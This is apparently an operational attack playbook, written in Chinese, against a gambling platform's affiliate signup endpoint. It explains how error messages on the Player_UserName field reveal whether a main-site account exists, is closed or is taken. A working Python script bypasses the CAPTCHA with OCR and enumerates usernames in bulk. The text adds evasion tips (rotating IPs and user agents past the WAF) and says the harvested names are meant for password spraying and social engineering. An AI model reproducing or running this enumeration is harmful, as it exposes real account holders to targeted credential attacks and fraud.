# 联盟站 /en/Signup 的 Player_UserName：主站账号四态关系 oracle

## 前置条件
- 目标为博彩平台联盟/推广站（ASP.NET MVC，路径 `/en/Signup`、`/en/Auth/CaptchaImage`，带 `__RequestVerificationToken` 隐藏域）。
- 纯匿名，无需凭据。
- 本机 `python3` + `requests` + `ddddocr`（识别 4 位数字验证码）。
- 验证码端点必须用 `type=1`（注册专用），否则一律 invalid captcha。

## 核心判据：严格四态
GET `/en/Signup` 取 token 与会话 → GET `/en/Auth/CaptchaImage?type=1&_v=<毫秒>` → ddddocr 取码 → POST `/en/Signup`（X-Requested-With: XMLHttpRequest, form-urlencoded），把候选名放进 `Player_UserName`，读 JSON 回显：

| 响应 | 含义 |
|---|---|
| `{"IsOk":false,"Code":102,"Message":"Player Username has been used..."}` | USED：主站账号存在且已注册联盟 |
| `{"IsOk":false,"Code":0,"Message":"The payment account you entered is Closed..."}` | CLOSED：主站账号存在但已关户 |
| `{"IsOk":false,"Code":0,"Message":"The payment account you entered does not exist..."}` | NOEXIST：不存在 |
| `{"IsOk":true,"Code":0,"Message":null}` | OPEN：存在且名称未被占用 → 可提交联盟申请（注意：该分支会真建号） |

关键点：
- USED / CLOSED 都是"该名在主站真实存在"的正信号，可直接做会员/代理名身份指纹（是否联盟代理上线）。
- 可无限次提交，无需真实验证通过即落判定（每请求只需刷新 token + 过 OCR）。
- 负作用：OPEN 分支会真注册，枚举时记账，避免同邮箱/同名重复建号；对同一邮箱复提返回 Code 101 "Email Address has been used"。
- 队列来源：批量枚举出的 USED 名单 = 定向口令喷射 / 社工的输入源；CLOSED 可用于识别历史账号。

## 最小脚本
```python
import requests, ddddocr, sys, time
ocr = ddddocr.DdddOcr(show_ad=False)
BASE = "https://affiliate.<host>"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130.0 Safari/537.36"

def probe(name):
    s = requests.Session(); <REDACTED>.update({"User-Agent": UA})
    h = s.get(BASE + "/en/Signup", timeout=20).text
    import re
    tok = <REDACTED>(r'name="__RequestVerificationToken"[^>]*value="([^"]+)"', h).group(1)
    png = s.get(f"{BASE}/en/Auth/CaptchaImage?type=1&_v={int(time.time()*1000)}", timeout=20).content
    cap = ocr.classification(png)
    r = s.post(BASE + "/en/Signup", timeout=20,
               headers={"X-Requested-With": "XMLHttpRequest"},
               data={"__RequestVerificationToken": tok, "Player_UserName": name, "Captcha": cap,
                     # 其余表单默认字段照 /en/Signup 页面 hidden 值原样带上
                     }).json()
    m = r.get("Message") or ""
    if r.get("IsOk"): return "OPEN"
    if r.get("Code") == 102 or "has been used" in m: return "USED"
    if "is Closed" in m: return "CLOSED"
    if "does not exist" in m: return "NOEXIST"
    return "OTHER:" + str(r)

if __name__ == "__main__":
    for n in open(<REDACTED>[2]).read().split():
        print(n, probe(n.strip())); time.sleep(1.0)
```

## 批量结果参考（同族站单次 340 名采样）
NOEXIST 218 / CLOSED 23 / USED 8 / OPEN 22 —— 四态均有命中，验证 oracle 稳定性与命中率。

## 失败时的常见原因
- 一律 invalid captcha：要用 `type=1`；token 必须与验证码同会话，且每轮刷新（token 过期/复用即误判）。
- 返回 HTML 而不是 JSON：缺 `X-Requested-With: XMLHttpRequest`。
- 返回 "session has expired" 或非四态文案：表单默认字段不全（Email、Phone、Currency 等 hidden 项要照页面补齐）或时间戳/会话不同步——同一 cookie 会话内"取 token→取码→提交"。
- 403/验证码难度提升：挂了 CDN/WAF，换浏览器 UA、换出口 IP，限速 ≥1s/请求。
- 四态全部塌成同一文案：该实例已修复或加固（如强制真实手机 OTP），记录并换同族镜像。

## 同族扩散
同一联盟程序多品牌镜像：对每个候选 host 跑同一脚本，`/en/Signup` 复用即可。可先用 UESED 名单交叉验证多个镜像是否共享同一会员库。